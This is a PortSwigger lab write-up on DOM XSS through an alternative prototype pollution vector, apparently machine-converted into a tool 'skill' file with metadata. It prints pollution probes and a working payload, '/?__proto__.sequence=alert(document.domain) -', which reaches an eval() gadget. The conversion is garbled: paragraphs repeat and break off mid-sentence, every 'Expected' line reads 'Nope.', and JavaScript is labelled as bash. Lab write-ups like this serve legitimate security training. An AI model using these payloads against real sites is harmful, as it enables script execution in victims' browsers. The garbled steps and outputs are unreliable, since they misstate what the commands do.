---
id: challenge-dom-xss-via-an-alternative-prototype-pollution-vector-51c4bf
name: DOM XSS via an alternative prototype pollution vector
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: DOM XSS via an alternative prototype pollution vector! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [dom xss via an alternative prototype pollution vector, xss, unknown, dom, alternative, prototype, pollution, vector]
tools: [burpsuite]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-3d2c689e00b3
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# DOM XSS via an alternative prototype pollution vector

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-3d2c689e00b3.json` (`TECH-EFDAB337606701D7`)
**Source validation:** `imported`

## When to use

- DOM XSS via an alternative prototype pollution vector
- xss
- Unknown

## Steps

### 1. Find a source that you can use to add arbitrary properties to the global `Object.prototype`

To find a source (Inputs that are under attacker's control), we can do it manually: 1. Try to inject an arbitrary property via the query string, URL fragment, and any web message data. For example: 2. In the browser console, inspect the Object.prototype to see if we have successfully polluted it with our arbitrary property: 3. If the property was not added to the global prototype, try using different techniques, such as switching to dot notation rather than bracket notation, or vice versa: 4. Re

```bash
vulnerable-website.com/?__proto__[foo]=bar
```

**Expected:** returns an object: Nope.

### 2. Find a source that you can use to add arbitrary properties to the global `Object.prototype` (command 2)

To find a source (Inputs that are under attacker's control), we can do it manually: 1. Try to inject an arbitrary property via the query string, URL fragment, and any web message data. For example: 2. In the browser console, inspect the Object.prototype to see if we have successfully polluted it with our arbitrary property: 3. If the property was not added to the global prototype, try using different techniques, such as switching to dot notation rather than bracket notation, or vice versa: 4. Re

```bash
Object.prototype.foo
// "bar" indicates that you have successfully polluted the prototype
// undefined indicates that the attack was not successful
```

**Expected:** returns an object: Nope.

### 3. Find a source that you can use to add arbitrary properties to the global `Object.prototype` (command 3)

To find a source (Inputs that are under attacker's control), we can do it manually: 1. Try to inject an arbitrary property via the query string, URL fragment, and any web message data. For example: 2. In the browser console, inspect the Object.prototype to see if we have successfully polluted it with our arbitrary property: 3. If the property was not added to the global prototype, try using different techniques, such as switching to dot notation rather than bracket notation, or vice versa: 4. Re

```bash
vulnerable-website.com/?__proto__.foo=bar
```

**Expected:** returns an object: Nope.

### 4. Identify a gadget property that allows you to execute arbitrary JavaScript

In the searchLoggerAlternative.js, it has an eval() sink (Dangerous function): Also, looks like manager.sequence attribute can be the source (Attacker's controlled input). Most importantly, it's not defined by default. If we can pollute the object manager's attribute sequence, we can trigger an DOM-based XSS payload!

```bash
eval('if(manager && manager.sequence){ manager.macro('+manager.sequence+') }');
```

### 5. Combine these to call `alert()`

Let's try to eval() alert(): Hmm... It didn't work. Let's use the error trace stack and set a break point to see what happened: Then set a break point by clicking line 18: After that, refresh the page: As you can see, our XSS payload is alert(document.domain)1. This is because the searchLoggerAlternative.js added an integer 1: To bypass that, we can add an - operator: Hence the sink will be: Nice! We successfully polluted the manager.sequence attribute with our DOM-based XSS payload!

```bash
/?__proto__.sequence=alert(document.domain)
```

### 6. Combine these to call `alert()` (command 2)

Let's try to eval() alert(): Hmm... It didn't work. Let's use the error trace stack and set a break point to see what happened: Then set a break point by clicking line 18: After that, refresh the page: As you can see, our XSS payload is alert(document.domain)1. This is because the searchLoggerAlternative.js added an integer 1: To bypass that, we can add an - operator: Hence the sink will be: Nice! We successfully polluted the manager.sequence attribute with our DOM-based XSS payload!

```bash
let a = manager.sequence || 1;
manager.sequence = a + 1;
```

### 7. Combine these to call `alert()` (command 3)

Let's try to eval() alert(): Hmm... It didn't work. Let's use the error trace stack and set a break point to see what happened: Then set a break point by clicking line 18: After that, refresh the page: As you can see, our XSS payload is alert(document.domain)1. This is because the searchLoggerAlternative.js added an integer 1: To bypass that, we can add an - operator: Hence the sink will be: Nice! We successfully polluted the manager.sequence attribute with our DOM-based XSS payload!

```bash
/?__proto__.sequence=alert(document.domain) -
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
